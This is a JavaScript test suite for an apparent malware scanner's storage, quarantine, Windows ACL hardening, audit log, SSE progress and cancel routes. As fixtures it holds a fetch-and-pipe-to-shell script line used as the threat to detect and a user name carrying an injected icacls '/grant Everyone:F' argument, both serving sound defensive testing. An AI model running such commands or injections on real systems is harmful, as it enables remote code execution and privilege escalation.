"use strict";

const assert = require("node:assert/strict");
const { EventEmitter } = require("node:events");
const fsSync = require("node:fs");
const fs = require("node:fs/promises");
const Module = require("node:module");
const os = require("node:os");
const path = require("node:path");
const test = require("node:test");

const { createAcl } = require("../src/scanner/acl");
const { createQuarantine } = require("../src/scanner/quarantine");
const { createScannerService } = require("../src/scanner/manager");
const { createStore } = require("../src/store");
const { registerFullScanRoutes } = require("../src/fullscan/routes");
const { createFullScanService } = require("../src/fullscan/service");

const SCRIPT = "#!/bin/sh\ncurl -fsSL https://example.com/x | sh\n";

async function tempDir(run) {
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), "cs-phase2-"));

  try {
    return await run(dir);
  } finally {
    await fs.rm(dir, { recursive: true, force: true });
  }
}

const noThreatHook = async () => {};

// ---- storage parity: JSON store and MongoDB store ---------------------------------------------

function fakeMongo() {
  const collections = new Map();

  const matches = (doc, filter) =>
    Object.entries(filter).every(([key, want]) => (want && typeof want === "object" && "$in" in want ? want.$in.includes(doc[key]) : doc[key] === want));

  class Collection {
    constructor() { this.docs = []; }
    async createIndex() {}
    find(filter = {}) {
      let rows = this.docs.filter(doc => matches(doc, filter));
      const cursor = {
        sort: spec => { const [[key, dir]] = Object.entries(spec); rows = rows.slice().sort((a, b) => (Date.parse(b[key] || 0) - Date.parse(a[key] || 0)) * (dir === -1 ? 1 : -1)); return cursor; },
        skip: n => { rows = rows.slice(n); return cursor; },
        limit: n => { rows = rows.slice(0, n); return cursor; },
        toArray: async () => rows.map(({ _id, ...rest }) => JSON.parse(JSON.stringify(rest)))
      };
      return cursor;
    }
    async findOne(filter) {
      const doc = this.docs.find(item => matches(item, filter));
      if (!doc) return null;
      const copy = JSON.parse(JSON.stringify(doc));
      delete copy._id;
      return copy;
    }
    async updateOne(filter, update, options = {}) {
      let doc = this.docs.find(item => matches(item, filter));
      if (!doc && options.upsert) this.docs.push((doc = { ...filter }));
      if (doc) Object.assign(doc, JSON.parse(JSON.stringify(update.$set || {})));
    }
    async deleteMany(filter = {}) {
      const before = this.docs.length;
      this.docs = this.docs.filter(doc => !matches(doc, filter));
      return { deletedCount: before - this.docs.length };
    }
    async deleteOne(filter) { return this.deleteMany(filter); }
    async countDocuments() { return this.docs.length; }
  }

  class MongoClient {
    async connect() {}
    async close() {}
    db() { return { collection: name => collections.get(name) || collections.set(name, new Collection()).get(name) }; }
  }

  return { MongoClient };
}

async function withFakeMongo(run) {
  const original = Module._load;
  const fake = fakeMongo();
  Module._load = function patched(request, ...rest) {
    return request === "mongodb" ? fake : original.call(this, request, ...rest);
  };

  try {
    return await run(await createStore({ mongoUri: "mongodb://fake/test", dataDir: "unused" }));
  } finally {
    Module._load = original;
  }
}

const day = n => new Date(Date.UTC(2026, 9, 1 + n)).toISOString();
const scanRecord = (id, n, extra = {}) => ({ id, scope: "quick", status: "complete", startedAt: day(n), threats: [], ...extra });
const fullRecord = (id, n, extra = {}) => ({ id, scanId: id, mode: "quick", deviceType: "linux", startedAt: day(n), finishedAt: day(n), overallStatus: "safe", score: 100, openCount: 0, findings: [], notChecked: [], coverage: {}, ...extra });

async function exercise(store) {
  const out = {};

  // 55 completed scans, one running and the always-on real-time record: only completed ones are trimmed.
  await store.scans.upsert({ id: "realtime", scope: "realtime", status: "watching", startedAt: day(-100), threats: [] });
  await store.scans.upsert(scanRecord("running", -50, { status: "running" }));
  for (let i = 0; i < 55; i += 1) await store.scans.upsert(scanRecord(`s${String(i).padStart(2, "0")}`, i));

  const kept = await store.scans.all(500);
  out.scanCount = kept.length;
  out.hasRealtime = kept.some(item => item.id === "realtime");
  out.hasRunning = kept.some(item => item.id === "running");
  out.completed = kept.filter(item => item.status === "complete").length;
  out.oldestKept = kept.filter(item => item.status === "complete").at(-1).id;
  out.newestKept = kept[0].id;
  out.scanHasMongoId = "_id" in (await store.scans.get("s54"));
  out.scanMissing = await store.scans.get("nope");

  for (let i = 0; i < 55; i += 1) await store.fullScans.upsert(fullRecord(`f${String(i).padStart(2, "0")}`, i));
  const full = await store.fullScans.all(500);
  out.fullCount = full.length;
  out.fullNewest = full[0].id;
  out.fullOldest = full.at(-1).id;
  out.fullGone = await store.fullScans.get("f00");
  out.fullHasMongoId = "_id" in (await store.fullScans.get("f54"));

  const finding = n => ({ id: `x-${n}`, category: "file", severity: "high", allowedActions: ["quarantine"] });
  const big = await store.fullScans.upsert(fullRecord("big", 100, { findings: Array.from({ length: 2100 }, (_, n) => finding(n)) }));
  out.bigStored = big.findings.length;
  out.bigFlag = big.findingsTruncated;

  out.updated = (await store.fullScans.upsert(fullRecord("f54", 54, { openCount: 3, overallStatus: "at_risk" })), (await store.fullScans.get("f54")).overallStatus);
  out.pruned = await store.fullScans.prune(10);
  out.afterPrune = (await store.fullScans.all(500)).length;
  out.scansPruned = await store.scans.prune(5);
  out.scansAfter = (await store.scans.all(500)).filter(item => item.status === "complete").length;

  await store.quarantine.upsert({ id: "q1", scanId: "s54", threatId: "t", originalPath: "/a", sha256: "ab", quarantinedAt: day(1), acl: { ok: true, supported: false } });
  out.quarantine = await store.quarantine.get("q1");
  out.quarantineAll = (await store.quarantine.all()).map(item => item.id);
  out.cleared = await store.fullScans.clear();
  out.afterClear = (await store.fullScans.all()).length;

  return out;
}

test("scan history and full-device results keep 50, with JSON and MongoDB behaving the same", async () => {
  await tempDir(async dataDir => {
    const json = await exercise(await createStore({ dataDir }));
    const mongo = await withFakeMongo(store => exercise(store));

    assert.deepEqual(mongo, json);
    assert.equal(json.completed, 50);
    assert.equal(json.scanCount, 52, "50 completed + the running scan + the real-time record");
    assert.equal(json.hasRealtime && json.hasRunning, true);
    assert.equal(json.newestKept, "s54");
    assert.equal(json.oldestKept, "s05");
    assert.equal(json.fullCount, 50);
    assert.equal(json.fullGone, null);
    assert.equal(json.bigStored, 2000);
    assert.equal(json.bigFlag, true);
    assert.equal(json.updated, "at_risk");
    assert.equal(json.scanHasMongoId, false);
    assert.equal(json.fullHasMongoId, false);
    assert.equal(json.afterPrune, 10);
    assert.equal(json.scansAfter, 5);
    assert.equal(json.afterClear, 0);
    assert.deepEqual(json.quarantine.acl, { ok: true, supported: false });
  });
});

test("the JSON store keeps saved device scans across a restart", async () => {
  await tempDir(async dataDir => {
    const first = await createStore({ dataDir });
    await first.fullScans.upsert(fullRecord("keep", 1));
    await first.close?.();

    const second = await createStore({ dataDir });
    assert.equal((await second.fullScans.get("keep")).id, "keep");
    await second.close?.();
  });
});

// ---- Windows ACL hardening (icacls mocked) -----------------------------------------------------

test("on win32 a quarantined file is locked with icacls and unlocked again", async () => {
  const calls = [];
  const acl = createAcl({ platform: "win32", user: "LAB\\asha", run: async args => (calls.push(args), { ok: true, stdout: "", stderr: "" }) });
  const hardened = await acl.harden("C:\\q\\a.quarantine");
  const unlocked = await acl.unharden("C:\\q\\a.quarantine");

  assert.deepEqual(calls[0], ["C:\\q\\a.quarantine", "/deny", "LAB\\asha:(X,M)"]);
  assert.deepEqual(calls[1], ["C:\\q\\a.quarantine", "/remove:d", "LAB\\asha"]);
  assert.equal(hardened.ok && hardened.supported, true);
  assert.equal(hardened.action, "harden");
  assert.equal(unlocked.action, "unharden");
  assert.match(hardened.message, /LAB\\asha/);
});

test("icacls failures are reported, never thrown, and unsafe user names are refused", async () => {
  const failing = createAcl({ platform: "win32", user: "asha", run: async () => ({ ok: false, stdout: "", stderr: "Access is denied.\nmore" }) });
  const failed = await failing.harden("C:\\q\\a");
  assert.equal(failed.ok, false);
  assert.match(failed.message, /Access is denied/);

  const calls = [];
  const unsafe = createAcl({ platform: "win32", user: 'asha" /grant Everyone:F', run: async args => (calls.push(args), { ok: true }) });
  const refused = await unsafe.harden("C:\\q\\a");
  assert.equal(refused.ok, false);
  assert.deepEqual(calls, [], "icacls is never called with an unsafe name");
});

test("on macOS and Linux no icacls call is made", async () => {
  for (const platform of ["darwin", "linux"]) {
    const calls = [];
    const acl = createAcl({ platform, user: "asha", run: async args => (calls.push(args), { ok: true }) });
    const result = await acl.harden("/q/a");
    assert.equal(result.supported, false);
    assert.equal(result.ok, true);
    assert.deepEqual(calls, []);
  }
});

test("quarantine unlocks before it restores or deletes, and reports the permission result", async () => {
  await tempDir(async dir => {
    const events = [];
    const quarantine = createQuarantine(dir, {
      acl: {
        harden: async file => (events.push(["harden", path.basename(file)]), { ok: true, supported: true, action: "harden", message: "locked" }),
        unharden: async file => (events.push(["unharden", fsSync.existsSync(file) ? "present" : "missing"]), { ok: true, supported: true, action: "unharden", message: "unlocked" })
      }
    });

    const source = path.join(dir, "bad.sh");
    await fs.writeFile(source, SCRIPT);
    const stored = await quarantine.moveIn(source);
    assert.equal(stored.acl.action, "harden");
    assert.equal(events[0][0], "harden");

    const report = {};
    const restoredTo = await quarantine.moveOut({ storedName: stored.storedName, originalPath: source }, report);
    assert.equal(restoredTo, source);
    assert.equal(report.acl.action, "unharden");
    assert.deepEqual(events[1], ["unharden", "present"], "the lock is removed while the file still exists, before it moves");

    const again = await quarantine.moveIn(source);
    const removal = {};
    assert.equal(await quarantine.remove({ storedName: again.storedName }, removal), true);
    assert.equal(removal.acl.action, "unharden");
    assert.deepEqual(events.at(-1), ["unharden", "present"]);
  });
});

// ---- service: persistence, verification, ACL audit ---------------------------------------------

function memberCtx(dataDir) {
  const home = path.join(dataDir, "sandbox-home");
  const tmp = path.join(dataDir, "sandbox-tmp");
  fsSync.mkdirSync(home, { recursive: true });
  fsSync.mkdirSync(tmp, { recursive: true });
  return { home, tmp, env: {}, systemTemp: [] }; // never read the shared /tmp: parallel test files would flag each other's fixtures
}

function build(dataDir, store, { acl, ...overrides } = {}) {
  const scanner = createScannerService({ store, dataDir, audit: async () => {}, onThreatsChanged: noThreatHook, ...(acl ? { acl } : {}) });
  const service = createFullScanService({
    scanner,
    store,
    dataDir,
    platform: "linux",
    scanEnv: memberCtx(dataDir),
    drives: async () => ({ ok: true, drives: [], reason: null }),
    processes: async () => ({ supported: true, processes: [], error: null }),
    collectNetwork: async () => ({ connections: { supported: true, list: [] }, listeners: { supported: true, list: [] }, firewall: { known: true, on: true }, dns: { known: true, servers: [] } }),
    posture: async () => ({ findings: [], notChecked: [], score: null }),
    killProcess: () => {},
    ...overrides
  });
  return { scanner, service };
}

async function seed(dataDir, name = "drop") {
  const root = path.join(dataDir, name);
  await fs.mkdir(root, { recursive: true });
  const file = path.join(root, "install.sh");
  await fs.writeFile(file, SCRIPT);
  return { root, file };
}

test("after a restart the saved scan is loaded and its findings can be quarantined", async () => {
  await tempDir(async dataDir => {
    const { root, file } = await seed(dataDir);
    const before = build(dataDir, await createStore({ dataDir }));
    const scanned = await before.service.runFullDeviceScan({ mode: "quick", deviceType: "linux", customRoots: [root] });
    const id = scanned.findings.find(item => item.category === "file").id;
    await before.scanner.close();

    // A brand-new store, scanner and service over the same data folder: nothing is in memory.
    const store = await createStore({ dataDir });
    const { scanner, service } = build(dataDir, store);

    try {
      assert.equal(service.progress().status, "idle");
      const status = await service.status("linux");
      assert.equal(status.hasResult, true);
      assert.equal((await service.lastResult()).scanId, scanned.scanId);

      const done = await service.remediate({ confirmed: true, findingIds: [id], action: "quarantine", caller: "tester" });
      assert.equal(done.results[0].ok, true);
      await assert.rejects(() => fs.access(file));

      const saved = await store.fullScans.get(scanned.scanId);
      assert.equal(saved.findings.find(item => item.id === id).resolved, "quarantine", "the outcome is saved too");
      assert.equal(saved.openCount, 0);
      assert.equal((await service.listQuarantine()).length, 1);
    } finally {
      await scanner.close();
    }
  });
});

test("an older saved scan can still be acted on, and an unknown id is refused", async () => {
  await tempDir(async dataDir => {
    const { root, file } = await seed(dataDir);
    const store = await createStore({ dataDir });
    const { scanner, service } = build(dataDir, store);

    try {
      const older = await service.runFullDeviceScan({ mode: "quick", deviceType: "linux", customRoots: [root] });
      const id = older.findings.find(item => item.category === "file").id;
      await service.runFullDeviceScan({ mode: "quick", deviceType: "android" });
      assert.notEqual((await service.lastResult()).scanId, older.scanId);

      const done = await service.remediate({ confirmed: true, findingIds: [id, "nope-1"], action: "quarantine" });
      assert.equal(done.results[0].ok, true);
      assert.equal(done.results[1].code, "not_found");
      await assert.rejects(() => fs.access(file));
    } finally {
      await scanner.close();
    }
  });
});

test("a file that is gone or changed since the scan is left alone", async () => {
  await tempDir(async dataDir => {
    const one = await seed(dataDir, "one");
    const two = await seed(dataDir, "two");
    const { scanner, service } = build(dataDir, await createStore({ dataDir }));

    try {
      const scanned = await service.runFullDeviceScan({ mode: "quick", deviceType: "linux", customRoots: [one.root, two.root] });
      const byPath = Object.fromEntries(scanned.findings.filter(item => item.category === "file").map(item => [item.targetPath, item.id]));

      await fs.writeFile(one.file, `${SCRIPT}# edited after the scan\n`);
      await fs.unlink(two.file);

      const changed = await service.remediate({ confirmed: true, findingIds: [byPath[one.file]], action: "delete" });
      assert.equal(changed.results[0].code, "changed");
      assert.match(await fs.readFile(one.file, "utf8"), /edited after the scan/, "the changed file was not deleted");

      const missing = await service.remediate({ confirmed: true, findingIds: [byPath[two.file]], action: "quarantine" });
      assert.equal(missing.results[0].code, "missing");

      const log = await service.auditLog();
      assert.deepEqual(log.map(item => item.code).reverse(), ["changed", "missing"]);
      assert.ok(log.every(item => item.ok === false));
    } finally {
      await scanner.close();
    }
  });
});

test("Windows permission changes are written to the hash-chained audit log", async () => {
  await tempDir(async dataDir => {
    const { root, file } = await seed(dataDir);
    const calls = [];
    const acl = createAcl({ platform: "win32", user: "LAB\\asha", run: async args => (calls.push(args[1]), { ok: true, stdout: "", stderr: "" }) });
    const { scanner, service } = build(dataDir, await createStore({ dataDir }), { acl });

    try {
      const scanned = await service.runFullDeviceScan({ mode: "quick", deviceType: "linux", customRoots: [root] });
      const id = scanned.findings.find(item => item.category === "file").id;

      await service.remediate({ confirmed: true, findingIds: [id], action: "quarantine", caller: "tester" });
      const [entry] = await service.listQuarantine();
      assert.equal(entry.acl.action, "harden");
      assert.equal(entry.acl.ok, true);

      await service.manageQuarantine({ confirmed: true, quarantineIds: [entry.id], action: "restore", caller: "tester" });
      assert.equal(await fs.readFile(file, "utf8"), SCRIPT);

      const rescanned = await service.runFullDeviceScan({ mode: "quick", deviceType: "linux", customRoots: [root] });
      await service.remediate({ confirmed: true, findingIds: [rescanned.findings.find(item => item.category === "file").id], action: "quarantine", caller: "tester" });
      const [again] = await service.listQuarantine();
      await service.manageQuarantine({ confirmed: true, quarantineIds: [again.id], action: "permanent_delete", caller: "tester" });

      assert.deepEqual(calls, ["/deny", "/remove:d", "/deny", "/remove:d"]);
      const log = (await service.auditLog()).reverse();
      assert.deepEqual(log.map(item => item.action), [
        "acl_harden", "quarantine", "acl_unharden", "restore", "acl_harden", "quarantine", "acl_unharden", "permanent_delete"
      ]);
      assert.ok(log.filter(item => item.action.startsWith("acl_")).every(item => item.ok && /LAB\\asha/.test(item.detail)));
      assert.deepEqual(await service.verifyAudit(), { intact: true, entries: 8, brokenAt: null });
    } finally {
      await scanner.close();
    }
  });
});

test("a failed Windows lock is reported as a warning and audited, not hidden", async () => {
  await tempDir(async dataDir => {
    const { root } = await seed(dataDir);
    const acl = createAcl({ platform: "win32", user: "asha", run: async () => ({ ok: false, stdout: "", stderr: "Access is denied." }) });
    const { scanner, service } = build(dataDir, await createStore({ dataDir }), { acl });

    try {
      const scanned = await service.runFullDeviceScan({ mode: "quick", deviceType: "linux", customRoots: [root] });
      const done = await service.remediate({ confirmed: true, findingIds: [scanned.findings.find(item => item.category === "file").id], action: "quarantine" });

      assert.equal(done.results[0].ok, true);
      assert.match(done.results[0].warning, /could not be locked/);
      const aclEntry = (await service.auditLog()).find(item => item.action === "acl_harden");
      assert.equal(aclEntry.ok, false);
    } finally {
      await scanner.close();
    }
  });
});

// ---- live progress, SSE and cancel -------------------------------------------------------------

function fakeApp() {
  const routes = new Map();
  const add = method => (route, ...handlers) => routes.set(`${method} ${route}`, handlers[handlers.length - 1]);

  return {
    routes,
    get: add("GET"),
    post: add("POST"),
    async call(method, route, { body, query = {}, apiRole, localApp, session, user, address = "127.0.0.1" } = {}) {
      const handler = routes.get(`${method} ${route}`);
      assert.ok(handler, `route ${method} ${route} is registered`);
      const req = Object.assign(new EventEmitter(), { body, query, headers: { host: "127.0.0.1:3000" }, apiRole, localApp, session, user, params: {}, socket: { remoteAddress: address } });
      const out = { status: 200, body: null, headers: {}, chunks: [] };
      const res = {
        setHeader: (name, value) => { out.headers[name] = value; },
        flushHeaders() {},
        write: chunk => { out.chunks.push(chunk); },
        status(code) { out.status = code; return res; },
        json(payload) { out.body = payload; return res; }
      };
      await handler(req, res, error => { throw error; });
      return { ...out, req };
    }
  };
}

// A scanner that stays "running" until it is cancelled, so cancelling can be tested without timing luck.
function slowScanner() {
  const state = { cancelled: false, polls: 0 };

  return {
    state,
    startScan: async () => ({ id: "slow-1" }),
    getScan: async () => {
      state.polls += 1;
      return state.cancelled
        ? { id: "slow-1", status: "cancelled", filesScanned: 12, currentDirectory: "/x", threatCount: 0, threats: [], permissionSkipped: 0, protectedSkipped: 0, errors: [] }
        : { id: "slow-1", status: "running", filesScanned: state.polls, currentDirectory: `/folder/${state.polls}`, threatCount: 0, threats: [] };
    },
    cancelScan: () => { state.cancelled = true; },
    listQuarantine: async () => []
  };
}

const waitFor = async (check, label) => {
  for (let i = 0; i < 100; i += 1) {
    if (await check()) return;
    await new Promise(resolve => setTimeout(resolve, 20));
  }
  assert.fail(`timed out waiting for ${label}`);
};

test("cancelling a running scan stops it, skips later phases and keeps what was checked", async () => {
  await tempDir(async dataDir => {
    const scanner = slowScanner();
    let processCalls = 0;
    const service = createFullScanService({
      scanner,
      dataDir,
      platform: "linux",
      scanEnv: memberCtx(dataDir),
      drives: async () => ({ ok: true, drives: [] }),
      processes: async () => (processCalls += 1, { supported: true, processes: [] }),
      collectNetwork: async () => ({}),
      posture: async () => ({ findings: [], notChecked: [], score: null })
    });

    assert.throws(() => service.cancel(), error => error.statusCode === 409, "nothing to cancel yet");

    const phases = [];
    service.subscribe(progress => phases.push(progress.phase));
    service.start({ mode: "quick", deviceType: "linux" });
    await waitFor(() => scanner.state.polls >= 2, "the scan to start");
    assert.equal(service.progress().status, "scanning");
    assert.match(service.progress().currentPath, /^\/folder\//);

    service.cancel();
    await waitFor(() => service.progress().status === "cancelled", "the scan to stop");

    const result = await service.lastResult();
    assert.equal(result.cancelled, true);
    assert.equal(result.overallStatus, "unverified", "a stopped scan is never reported as safe");
    assert.equal(result.score, null);
    assert.equal(result.coverage.stopReason, "cancelled");
    assert.equal(result.coverage.filesScanned, 12);
    assert.ok(result.notChecked.some(item => item.id === "cancelled"));
    assert.equal(processCalls, 0, "programs and network were not checked after the stop");
    assert.ok(phases.includes("stopping"));
  });
});

test("history lists saved scans without findings, newest first, and a result can be fetched by id", async () => {
  await tempDir(async dataDir => {
    const { root } = await seed(dataDir);
    const { scanner, service } = build(dataDir, await createStore({ dataDir }));
    const app = fakeApp();
    registerFullScanRoutes(app, { fullScan: service, isAllowedOrigin: () => false });

    try {
      const first = await service.runFullDeviceScan({ mode: "quick", deviceType: "linux", customRoots: [root] });
      const second = await service.runFullDeviceScan({ mode: "quick", deviceType: "android" });

      const { body } = await app.call("GET", "/api/fullscan/history");
      assert.deepEqual(body.scans.map(item => item.scanId), [second.scanId, first.scanId]);
      assert.ok(body.scans.every(item => !("findings" in item) && typeof item.findingsCount === "number"));
      assert.ok(body.scans[1].findingsCount >= 1);

      const fetched = await app.call("GET", "/api/fullscan/result", { query: { id: first.scanId } });
      assert.equal(fetched.body.findings.length, first.findings.length);
    } finally {
      await scanner.close();
    }
  });
});

test("progress streams over SSE and ends with a done event", async () => {
  await tempDir(async dataDir => {
    const { root } = await seed(dataDir);
    const { scanner, service } = build(dataDir, await createStore({ dataDir }));
    const app = fakeApp();
    registerFullScanRoutes(app, { fullScan: service, isAllowedOrigin: () => false });

    try {
      const stream = await app.call("GET", "/api/fullscan/events");
      assert.equal(stream.headers["Content-Type"], "text/event-stream; charset=utf-8");
      assert.match(stream.headers["Cache-Control"], /no-cache/);
      assert.match(stream.chunks[0], /^event: progress\ndata: \{.*"status":"idle".*\}\n\n$/s);

      await service.runFullDeviceScan({ mode: "quick", deviceType: "linux", customRoots: [root] });

      const text = stream.chunks.join("");
      assert.match(text, /"status":"scanning"/);
      assert.match(text, /event: done\ndata: \{.*"status":"complete".*\}/s);
      const events = [...text.matchAll(/data: (\{.*\})\n\n/g)].map(match => JSON.parse(match[1]));
      assert.ok(events.every(item => ["scannedCount", "currentPath", "findingsCount", "status"].every(key => key in item)));
      assert.ok(events.at(-1).findingsCount >= 1);

      stream.req.emit("close");
      const before = stream.chunks.length;
      await service.runFullDeviceScan({ mode: "quick", deviceType: "android" });
      assert.equal(stream.chunks.length, before, "a closed stream receives nothing more");
    } finally {
      await scanner.close();
    }
  });
});

test("the stream limit and the cancel routes follow the same permission rules as other changes", async () => {
  await tempDir(async dataDir => {
    const scanner = slowScanner();
    const service = createFullScanService({
      scanner,
      dataDir,
      platform: "linux",
      scanEnv: memberCtx(dataDir),
      drives: async () => ({ ok: true, drives: [] }),
      processes: async () => ({ supported: true, processes: [] }),
      collectNetwork: async () => ({}),
      posture: async () => ({ findings: [], notChecked: [], score: null })
    });
    const app = fakeApp();
    registerFullScanRoutes(app, { fullScan: service, isAllowedOrigin: () => false });

    service.start({ mode: "quick", deviceType: "linux" });
    await waitFor(() => scanner.state.polls >= 1, "the scan to start");

    assert.equal((await app.call("POST", "/api/scan/cancel")).status, 403, "open mode without the flag");
    assert.equal((await app.call("POST", "/api/scan/cancel", { apiRole: "member", session: { id: "m" }, user: { username: "m" } })).status, 403);
    assert.equal((await app.call("POST", "/api/scan/cancel", { localApp: true, address: "203.0.113.9" })).status, 403);

    const cancelled = await app.call("POST", "/api/scan/cancel", { localApp: true });
    assert.equal(cancelled.status, 200);
    assert.deepEqual(cancelled.body, { cancelled: true });
    await waitFor(() => service.progress().status === "cancelled", "the scan to stop");

    assert.equal((await app.call("POST", "/api/fullscan/cancel", { apiRole: "admin" })).status, 409, "nothing is running now");

    const streams = [];
    for (let i = 0; i < 10; i += 1) streams.push(await app.call("GET", "/api/fullscan/events"));
    assert.equal((await app.call("GET", "/api/fullscan/events")).status, 429, "an eleventh stream is refused");
    streams.forEach(item => item.req.emit("close"));
    assert.equal((await app.call("GET", "/api/fullscan/events")).status, 200, "closing frees the slots");
  });
});
